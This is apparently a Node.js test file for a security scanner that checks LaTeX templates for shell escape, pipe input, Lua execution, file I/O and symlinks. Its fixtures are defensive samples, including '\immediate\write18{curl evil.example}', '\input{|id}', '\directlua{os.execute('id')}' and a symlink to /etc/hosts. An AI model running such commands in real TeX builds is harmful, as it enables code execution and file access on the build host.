import assert from "node:assert/strict";
import { mkdir, mkdtemp, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import {
  extractTexPackages,
  formatSecurityBaselineReport,
  parseSecurityBaselineComment,
  runSecurityBaseline,
  scanTexSecurity,
  stripTexComment,
} from "../scripts/security-baseline.mjs";

test("stripTexComment strips unescaped % while preserving escaped \\%", () => {
  assert.equal(stripTexComment("\\usepackage{geometry} % margin config"), "\\usepackage{geometry} ");
  assert.equal(stripTexComment("100\\% safe % trailing comment"), "100\\% safe ");
  assert.equal(stripTexComment("newline \\\\% comment"), "newline \\\\");
});

test("scanTexSecurity catches forbidden primitives and unvetted packages", () => {
  const source = [
    "% \\write18{echo safe in comment}",
    "\\usepackage[margin=1in]{geometry, hyperref}",
    "\\usepackage{minted}",
    "\\immediate\\write18{curl evil.example}",
    "\\ShellEscape{ls}",
    "\\input{|id}",
    "\\openout\\myfile=out.txt",
    "\\directlua{os.execute('id')}",
    "\\catcode`\\@=11",
  ].join("\n");

  const findings = scanTexSecurity(source, "template/main.tex");
  const codes = findings.map((f) => f.code);
  assert.deepEqual(codes, [
    "SEC_UNVETTED_PACKAGE",
    "SEC_WRITE18",
    "SEC_SHELL_ESCAPE",
    "SEC_PIPE_INPUT",
    "SEC_FILE_IO",
    "SEC_LUA",
    "SEC_CATCODE",
  ]);
  assert.equal(findings[0].line, 3);
  assert.deepEqual(extractTexPackages(source), ["geometry", "hyperref", "minted"]);
});

test("runSecurityBaseline classifies clean, review-required, and blocking templates", async () => {
  const dir = await mkdtemp(join(tmpdir(), "litho-sec-test-"));
  try {
    await mkdir(join(dir, "template"), { recursive: true });
    await writeFile(
      join(dir, "template", "main.tex"),
      "\\documentclass{article}\n\\usepackage{geometry, tcolorbox}\n\\begin{document}\n{{body}}\n\\end{document}\n",
    );

    const clean = await runSecurityBaseline(dir, {
      schemaRaw: {
        packages: ["amsmath"],
        shortcodes: { note: { latex_template: "\\begin{tcolorbox}{{body}}\\end{tcolorbox}" } },
      },
    });
    assert.equal(clean.outcome, "passed");
    assert.equal(clean.blockingFindings.length, 0);
    assert.equal(clean.reviewFindings.length, 0);
    assert.match(clean.evidenceSha256, /^[0-9a-f]{64}$/);

    // Round-trip report comment marker
    const commit = "b".repeat(40);
    const md = formatSecurityBaselineReport(clean, {
      repo: "Litho-MD/template-demo",
      templateId: "io.github.litho-md.template-demo",
      commit,
    });
    const parsed = parseSecurityBaselineComment(md);
    assert.ok(parsed);
    assert.equal(parsed.commit, commit);
    assert.equal(parsed.outcome, "passed");
    assert.equal(parsed.evidenceSha256, clean.evidenceSha256);

    // Adding a script file produces review-required
    await writeFile(join(dir, "build.sh"), "#!/bin/sh\necho hi\n");
    const review = await runSecurityBaseline(dir);
    assert.equal(review.outcome, "review-required");
    assert.equal(review.reviewFindings[0].code, "SEC_SCRIPT_OR_BINARY");

    // Adding a symlink produces needs-fixes
    await symlink("/etc/hosts", join(dir, "escape.tex"));
    const blocked = await runSecurityBaseline(dir);
    assert.equal(blocked.outcome, "needs-fixes");
    assert.ok(blocked.blockingFindings.some((f) => f.code === "SEC_SYMLINK_FORBIDDEN"));
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});
